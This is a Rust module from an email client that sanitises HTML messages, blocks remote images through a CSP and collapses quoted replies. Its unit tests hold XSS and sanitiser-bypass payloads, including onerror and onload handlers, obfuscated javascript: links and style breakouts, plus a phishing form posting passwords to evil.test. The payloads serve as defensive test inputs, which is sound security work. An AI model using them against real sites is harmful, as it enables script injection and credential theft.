use crate::models::SanitizedHtmlResult;
use regex::Regex;
use std::borrow::Cow;
use std::collections::{HashMap, HashSet};
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Arc, OnceLock};

/// Tags kept in rendered email HTML. Everything else is unwrapped (its text content stays),
/// except the tags in [`DROP_WITH_CONTENT_TAGS`].
const ALLOWED_TAGS: &[&str] = &[
    // layout
    "table", "tbody", "thead", "tfoot", "tr", "td", "th", "caption", "colgroup", "col",
    "div", "span", "p", "br", "hr", "center", "section", "article", "header", "footer",
    "main", "nav", "address", "figure", "figcaption",
    // text
    "font", "b", "i", "u", "s", "strike", "strong", "em", "small", "big", "sub", "sup",
    "tt", "mark", "ins", "del", "abbr", "cite", "q", "kbd", "samp", "var", "wbr",
    "h1", "h2", "h3", "h4", "h5", "h6", "ul", "ol", "li", "dl", "dt", "dd",
    "blockquote", "pre", "code",
    // media / links
    "img", "a",
    // Stylesheets in email are layout-critical. They cannot run script (no allow-scripts in
    // the iframe sandbox, CSP `default-src 'none'`) and html5ever ends RAWTEXT at the first
    // `</style`, so the serialized content can never break out of the element. Foreign-namespace
    // (`<svg><style>` / `<math>…<style>`) variants are dropped by ammonia's namespace check and
    // by dropping svg/math completely below.
    "style",
];

/// Tags removed together with everything inside them.
const DROP_WITH_CONTENT_TAGS: &[&str] = &[
    "script", "noscript", "template", "title", "iframe", "frame", "frameset", "object",
    "embed", "applet", "form", "svg", "math", "noembed", "noframes",
];

/// Presentational attributes allowed on every allowed tag.
const GENERIC_ATTRIBUTES: &[&str] = &[
    "style", "class", "id", "align", "valign", "width", "height", "bgcolor", "color", "border",
    "cellpadding", "cellspacing", "colspan", "rowspan", "face", "size", "dir", "lang", "alt",
    "title", "nowrap", "span",
];

// tel:/sms: are common in email signatures; they only hand a number to the OS.
const URL_SCHEMES: &[&str] = &["http", "https", "mailto", "tel", "sms", "cid", "data"];

fn remote_url_in_css_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    // Matches url(http://…), url("https://…") and url(//…) – also with the quote serialized as
    // `&quot;` inside a style attribute.
    RE.get_or_init(|| {
        Regex::new(r#"(?i)url\(\s*(?:["']|&quot;|&#39;)?\s*(?:https?:)?//"#).unwrap()
    })
}

fn body_tag_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"(?is)<body\b([^>]*)>").unwrap())
}

fn is_remote_url(value: &str) -> bool {
    let v = value.trim_start().to_ascii_lowercase();
    v.starts_with("http://") || v.starts_with("https://") || v.starts_with("//")
}

fn email_cleaner(remote_seen: Arc<AtomicBool>) -> ammonia::Builder<'static> {
    let mut builder = ammonia::Builder::default();
    let mut tag_attributes: HashMap<&'static str, HashSet<&'static str>> = HashMap::new();
    tag_attributes.insert("a", ["href"].into_iter().collect());
    tag_attributes.insert("img", ["src", "hspace", "vspace"].into_iter().collect());
    tag_attributes.insert("style", ["media", "type"].into_iter().collect());
    tag_attributes.insert("ol", ["start", "type"].into_iter().collect());
    tag_attributes.insert("ul", ["type"].into_iter().collect());
    tag_attributes.insert("li", ["type", "value"].into_iter().collect());
    // `type="cite"` marks quoted history (see `collapse_quoted_history`).
    tag_attributes.insert("blockquote", ["type"].into_iter().collect());

    builder
        .tags(ALLOWED_TAGS.iter().copied().collect())
        .clean_content_tags(DROP_WITH_CONTENT_TAGS.iter().copied().collect())
        .generic_attributes(GENERIC_ATTRIBUTES.iter().copied().collect())
        .tag_attributes(tag_attributes)
        .tag_attribute_values(HashMap::new())
        .set_tag_attribute_values(HashMap::new())
        .url_schemes(URL_SCHEMES.iter().copied().collect())
        .url_relative(ammonia::UrlRelative::PassThrough)
        .link_rel(Some("noopener noreferrer"))
        .strip_comments(true)
        .attribute_filter(move |element, attribute, value| {
            match (element, attribute) {
                // data: URLs only for images, never as link targets.
                ("a", "href") if value.trim_start().to_ascii_lowercase().starts_with("data:") => {
                    None
                }
                ("img", "src") => {
                    if is_remote_url(value) {
                        remote_seen.store(true, Ordering::Relaxed);
                    }
                    Some(Cow::Borrowed(value))
                }
                _ => Some(Cow::Borrowed(value)),
            }
        });
    builder
}

struct CleanedHtml {
    /// Sanitized attributes of the email's own `<body>` tag (leading space included), so
    /// background colours set there still apply to our body like they did before.
    body_attrs: String,
    content: String,
    has_remote_images: bool,
}

fn clean_email_html(raw_html: &str) -> CleanedHtml {
    let remote_seen = Arc::new(AtomicBool::new(false));
    let cleaner = email_cleaner(remote_seen.clone());
    let content = cleaner.clean(raw_html).to_string();

    // The fragment parser drops <body> and its attributes; clean them separately as a div.
    let body_attrs = body_tag_re()
        .captures(raw_html)
        .and_then(|c| c.get(1))
        .map(|attrs| cleaner.clean(&format!("<div{}></div>", attrs.as_str())).to_string())
        .and_then(|div| {
            div.strip_prefix("<div")
                .and_then(|rest| rest.strip_suffix("></div>"))
                .filter(|attrs| attrs.is_empty() || attrs.starts_with(' '))
                .map(str::to_string)
        })
        .unwrap_or_default();

    let has_remote_images = remote_seen.load(Ordering::Relaxed)
        || remote_url_in_css_re().is_match(&content)
        || remote_url_in_css_re().is_match(&body_attrs);
    CleanedHtml { body_attrs, content, has_remote_images }
}

fn style_script_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(r"(?is)<script\b[^>]*>.*?</script\s*>|<style\b[^>]*>.*?</style\s*>").unwrap()
    })
}

fn block_break_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"(?i)</?(br|p|div|li|tr|h[1-6])\b[^>]*>").unwrap())
}

fn any_tag_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"<[^>]+>").unwrap())
}

fn quote_split_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(concat!(
            r"(?is)",
            r#"<div\b[^>]*\bclass\s*=\s*["'][^"']*gmail_quote[^"']*["'][^>]*>"#,
            r#"|<div\b[^>]*\bid\s*=\s*["'](?:divRplyFwdMsg|appendonsend)["'][^>]*>"#,
            r#"|<div\b[^>]*\bstyle\s*=\s*["'][^"']*border-top\s*:\s*solid\s*#[0-9a-f]{3,6}[^"']*["'][^>]*>"#,
            r#"|<hr\b[^>]*>\s*(?:<[^>]+>\s*)*(?:Von|From)\s*:"#,
            r#"|<blockquote\b[^>]*\btype\s*=\s*["']cite["'][^>]*>"#
        ))
        .unwrap()
    })
}

fn collapse_quoted_history(html: &str) -> String {
    if let Some(m) = quote_split_re().find(html) {
        let idx = m.start();
        // Only collapse if there is meaningful message content before the quoted block
        if idx > 24 {
            let (head, tail) = html.split_at(idx);
            let title = crate::i18n::tr("Zitierten Text anzeigen", "Show quoted text");
            return format!(
                r#"{head}<details class="xc-quoted"><summary class="xc-quote-btn" title="{title}">•••</summary><div class="xc-quote-body">{tail}</div></details>"#
            );
        }
    }
    html.to_string()
}

pub fn build_sandboxed_html(
    raw_html: &str,
    fallback_text: &str,
    allow_remote_images: bool,
    dark_canvas: bool,
) -> SanitizedHtmlResult {
    let (content, has_remote, body_attrs) = if !raw_html.trim().is_empty() {
        let cleaned = clean_email_html(raw_html);
        (
            collapse_quoted_history(&cleaned.content),
            cleaned.has_remote_images,
            cleaned.body_attrs,
        )
    } else {
        let escaped = html_escape(fallback_text);
        (format!(r#"<div class="xc-plain">{escaped}</div>"#), false, String::new())
    };

    let img_src = if allow_remote_images {
        "img-src data: cid: https: http:;"
    } else {
        "img-src data: cid:;"
    };
    let csp = format!("default-src 'none'; style-src 'unsafe-inline'; font-src data:; {img_src}");

    // Crisp white canvas for light mode; smart dark reader canvas for dark mode
    // (inverts light HTML email backgrounds cleanly to #1f1f1f while keeping images/videos natural).
    let (bg, fg, extra_filter) = if dark_canvas {
        (
            "#ffffff",
            "#1a1a1a",
            "html { background: #ffffff; filter: invert(0.88) hue-rotate(180deg); } img, picture, video, svg { filter: invert(1) hue-rotate(180deg); }",
        )
    } else {
        ("#ffffff", "#1f1f1f", "")
    };

    let html = format!(
        r#"<!doctype html>
<html>
<head>
<meta charset="utf-8" />
<meta name="referrer" content="no-referrer" />
<meta http-equiv="Content-Security-Policy" content="{csp}" />
<base target="_blank" />
<style>
  html, body {{
    margin: 0;
    padding: 0;
    height: auto !important;
    min-height: 0 !important;
    overflow: hidden;
    background: {bg};
    color: {fg};
    font-family: 'Segoe UI Variable', 'Segoe UI', system-ui, -apple-system, sans-serif;
    font-size: 14px;
    line-height: 1.55;
    word-wrap: break-word;
    overflow-wrap: anywhere;
  }}
  #xc-root {{
    padding: 16px 20px;
    overflow-x: auto;
  }}
  a {{ color: #0f6cbd; }}
  /* height:auto keeps the aspect ratio when max-width shrinks an image, but only for images
     that set a width: on height-only images it would discard the height (huge logos). */
  img {{ max-width: 100%; }}
  img[width] {{ height: auto; }}
  table {{ max-width: 100% !important; }}
  pre, code {{ font-family: 'Cascadia Code', Consolas, monospace; white-space: pre-wrap; }}
  blockquote {{ margin: 8px 0; padding-left: 12px; border-left: 3px solid #d1d1d1; opacity: 0.85; }}
  .xc-plain {{ white-space: pre-wrap; }}
  .xc-quoted {{ margin-top: 14px; }}
  .xc-quote-btn {{
    display: inline-flex;
    align-items: center;
    justify-content: center;
    list-style: none;
    cursor: pointer;
    user-select: none;
    padding: 1px 10px;
    border-radius: 12px;
    border: 1px solid #c8c8c8;
    background: #f0f0f0;
    color: #444444;
    font-size: 12px;
    letter-spacing: 2px;
    line-height: 18px;
  }}
  .xc-quote-btn::-webkit-details-marker {{ display: none; }}
  .xc-quote-btn:hover {{ background: #e2e2e2; }}
  .xc-quote-body {{ margin-top: 12px; }}
  {extra_filter}
</style>
</head>
<body{body_attrs}>
<div id="xc-root">
{content}
</div>
</body>
</html>"#
    );

    SanitizedHtmlResult {
        html,
        has_blocked_remote_images: has_remote && !allow_remote_images,
    }
}

pub fn html_to_plain_text(html: &str) -> String {
    if html.trim().is_empty() {
        return String::new();
    }
    let s = style_script_re().replace_all(html, "");
    let s = block_break_re().replace_all(&s, "\n");
    let s = any_tag_re().replace_all(&s, "");
    decode_basic_entities(&s).trim().to_string()
}

pub fn html_escape(input: &str) -> String {
    input
        .replace('&', "&amp;")
        .replace('<', "&lt;")
        .replace('>', "&gt;")
        .replace('"', "&quot;")
}

pub fn decode_basic_entities(input: &str) -> String {
    input
        .replace("&nbsp;", " ")
        .replace("&amp;", "&")
        .replace("&lt;", "<")
        .replace("&gt;", ">")
        .replace("&quot;", "\"")
        .replace("&#39;", "'")
}

#[cfg(test)]
mod tests {
    use super::*;

    fn clean(raw: &str) -> String {
        clean_email_html(raw).content
    }

    #[test]
    fn svg_onload_without_whitespace_is_removed() {
        for raw in [
            r#"<svg/onload=alert(1)>"#,
            r#"<p>Hi</p><svg/onload="alert(1)"><circle r=5 /></svg>"#,
            r#"<img/src="x"/onerror=alert(1)>"#,
        ] {
            let out = clean(raw);
            assert!(!out.contains("onload"), "{out}");
            assert!(!out.contains("onerror"), "{out}");
            assert!(!out.contains("<svg"), "{out}");
            assert!(!out.contains("alert"), "{out}");
        }
    }

    #[test]
    fn unclosed_script_is_removed_with_its_content() {
        let out = clean("<div>Hallo<script>alert(document.cookie)");
        assert!(!out.contains("<script"), "{out}");
        assert!(!out.contains("alert"), "{out}");
        assert!(out.contains("Hallo"), "{out}");

        let out = clean("<p>a</p><SCRIPT type=text/javascript>evil()</SCRIPT ><p>b</p>");
        assert!(!out.to_ascii_lowercase().contains("<script"), "{out}");
        assert!(!out.contains("evil"), "{out}");
    }

    #[test]
    fn unquoted_javascript_href_is_removed() {
        for raw in [
            "<a href=javascript:alert(1)>klick</a>",
            "<a href= JaVaScRiPt:alert(1)>klick</a>",
            "<a href=\"java\tscript:alert(1)\">klick</a>",
            "<a href=\"&#106;avascript:alert(1)\">klick</a>",
            "<a href=\"data:text/html,<script>alert(1)</script>\">klick</a>",
        ] {
            let out = clean(raw);
            let lower = out.to_ascii_lowercase();
            assert!(!lower.contains("javascript"), "{out}");
            assert!(!lower.contains("data:"), "{out}");
            assert!(!lower.contains("href"), "{out}");
            assert!(out.contains("klick"), "{out}");
        }
    }

    #[test]
    fn unclosed_form_is_removed() {
        let out = clean(
            r#"<p>Bitte bestätigen</p><form action="https://evil.test/steal" method=post><input name=pw type=password><button>Login</button>"#,
        );
        assert!(!out.contains("<form"), "{out}");
        assert!(!out.contains("<input"), "{out}");
        assert!(!out.contains("<button"), "{out}");
        assert!(!out.contains("evil.test"), "{out}");
        assert!(out.contains("Bitte bestätigen"), "{out}");
    }

    #[test]
    fn style_breakouts_cannot_inject_markup() {
        for raw in [
            "<style>p{color:red}</style><script>alert(1)</script>",
            "<style>p{color:red}</style ><img src=x onerror=alert(1)>",
            "<svg><style><img src=x onerror=alert(1)></style></svg>",
            "<math><mtext><table><mglyph><style><img src=x onerror=alert(1)></style>",
            "<noscript><style></noscript><img src=x onerror=alert(1)></style>",
        ] {
            let out = clean(raw);
            assert!(!out.contains("onerror"), "{raw} -> {out}");
            assert!(!out.contains("<script"), "{raw} -> {out}");
        }
    }

    #[test]
    fn newsletter_table_layout_survives() {
        let raw = r##"<!DOCTYPE html><html><head><title>Newsletter</title>
<meta charset="utf-8"><style type="text/css">.btn{background:#0f6cbd;color:#fff}@media (max-width:600px){.col{width:100%!important}}</style></head>
<body bgcolor="#f4f4f4" style="margin:0;background-color:#f4f4f4" onload="track()">
<!--[if mso]><table><tr><td><![endif]-->
<center><table width="600" cellpadding="0" cellspacing="0" border="0" align="center" bgcolor="#ffffff" style="border-collapse:collapse">
<tr><td class="col" valign="top" style="padding:20px;font-family:Arial,sans-serif" colspan="2">
<font face="Arial" size="2" color="#333333"><b>Hallo</b> &amp; willkommen!</font>
<img src="cid:logo@xc" width="120" height="40" alt="Logo" style="display:block">
<img src="data:image/png;base64,iVBORw0KGgo=" alt="Pixel">
<a href="https://example.com/angebot" class="btn" style="padding:8px 16px">Zum Angebot</a>
<a href="mailto:info@example.com">Kontakt</a>
</td></tr></table></center></body></html>"##;
        let cleaned = clean_email_html(raw);
        let out = &cleaned.content;
        for needle in [
            r##"<table width="600" cellpadding="0" cellspacing="0" border="0" align="center" bgcolor="#ffffff" style="border-collapse:collapse">"##,
            r#"<td class="col" valign="top" style="padding:20px;font-family:Arial,sans-serif" colspan="2">"#,
            r##"<font face="Arial" size="2" color="#333333"><b>Hallo</b> &amp; willkommen!</font>"##,
            r#"<img src="cid:logo@xc" width="120" height="40" alt="Logo" style="display:block">"#,
            r#"<img src="data:image/png;base64,iVBORw0KGgo=" alt="Pixel">"#,
            r#"<a href="https://example.com/angebot" class="btn" style="padding:8px 16px" rel="noopener noreferrer">Zum Angebot</a>"#,
            r#"<a href="mailto:info@example.com" rel="noopener noreferrer">Kontakt</a>"#,
            "<center>",
            r#"<style type="text/css">.btn{background:#0f6cbd;color:#fff}@media (max-width:600px){.col{width:100%!important}}</style>"#,
        ] {
            assert!(out.contains(needle), "missing {needle}\nin {out}");
        }
        // head-only content does not leak into the visible body
        assert!(!out.contains("Newsletter"), "{out}");
        assert!(!out.contains("<meta"), "{out}");
        assert!(!out.contains("[if mso]"), "{out}");
        assert!(!cleaned.has_remote_images);

        assert_eq!(
            cleaned.body_attrs,
            r##" bgcolor="#f4f4f4" style="margin:0;background-color:#f4f4f4""##
        );
        let doc = build_sandboxed_html(raw, "", false, false);
        assert!(doc
            .html
            .contains(r##"<body bgcolor="#f4f4f4" style="margin:0;background-color:#f4f4f4">"##));
        assert!(!doc.html.contains("track()"));
    }

    #[test]
    fn remote_images_are_detected_and_blocked_by_csp() {
        for raw in [
            r#"<img alt="a>b" src="https://tracker.test/p.gif">"#,
            r#"<img src=HTTP://tracker.test/p.gif>"#,
            r#"<img src="//tracker.test/p.gif">"#,
            r#"<table><tr><td style="background-image:url('https://cdn.test/bg.png')">x</td></tr></table>"#,
            r#"<div style='background:url("https://cdn.test/bg.png")'>x</div>"#,
            r#"<style>.h{background:url(https://cdn.test/bg.png)}</style>"#,
        ] {
            assert!(clean_email_html(raw).has_remote_images, "{raw}");
            let blocked = build_sandboxed_html(raw, "", false, false);
            assert!(blocked.has_blocked_remote_images, "{raw}");
            assert!(blocked.html.contains("img-src data: cid:;"));
            let allowed = build_sandboxed_html(raw, "", true, false);
            assert!(!allowed.has_blocked_remote_images, "{raw}");
            assert!(allowed.html.contains("img-src data: cid: https: http:;"));
        }
        assert!(
            !clean_email_html(r#"<img src="cid:a@b"><a href="https://x.test">x</a>"#).has_remote_images
        );
    }

    #[test]
    fn document_shell_and_fallback_are_kept() {
        let doc = build_sandboxed_html("", "Hallo <Welt> & \"du\"", false, true);
        assert!(doc
            .html
            .contains(r#"<div class="xc-plain">Hallo &lt;Welt&gt; &amp; &quot;du&quot;</div>"#));
        assert!(doc.html.contains("Content-Security-Policy"));
        assert!(doc.html.contains(r#"<base target="_blank" />"#));
        assert!(doc.html.contains("filter: invert(0.88)"));
        assert!(doc.html.contains("<body>\n"));
        assert!(!doc.has_blocked_remote_images);

        // A <base>/<meta> smuggled in by the email is dropped
        let doc = build_sandboxed_html(
            r#"<base href="https://evil.test/"><meta http-equiv="refresh" content="0;url=https://evil.test">Hi"#,
            "",
            false,
            false,
        );
        assert!(!doc.html.contains("evil.test"));
    }

    #[test]
    fn quoted_history_is_still_collapsed() {
        let raw = r#"<div>Danke für die Info, ich melde mich morgen.</div><div class="gmail_quote"><div>Am Montag schrieb Bob:</div><blockquote>alt</blockquote></div>"#;
        let doc = build_sandboxed_html(raw, "", false, false);
        assert!(doc.html.contains(r#"<details class="xc-quoted">"#), "{}", doc.html);

        let raw = r#"<p>Kurze Antwort hier, siehe unten bitte.</p><blockquote type="cite">alt</blockquote>"#;
        let doc = build_sandboxed_html(raw, "", false, false);
        assert!(doc.html.contains(r#"<details class="xc-quoted">"#), "{}", doc.html);
    }
}
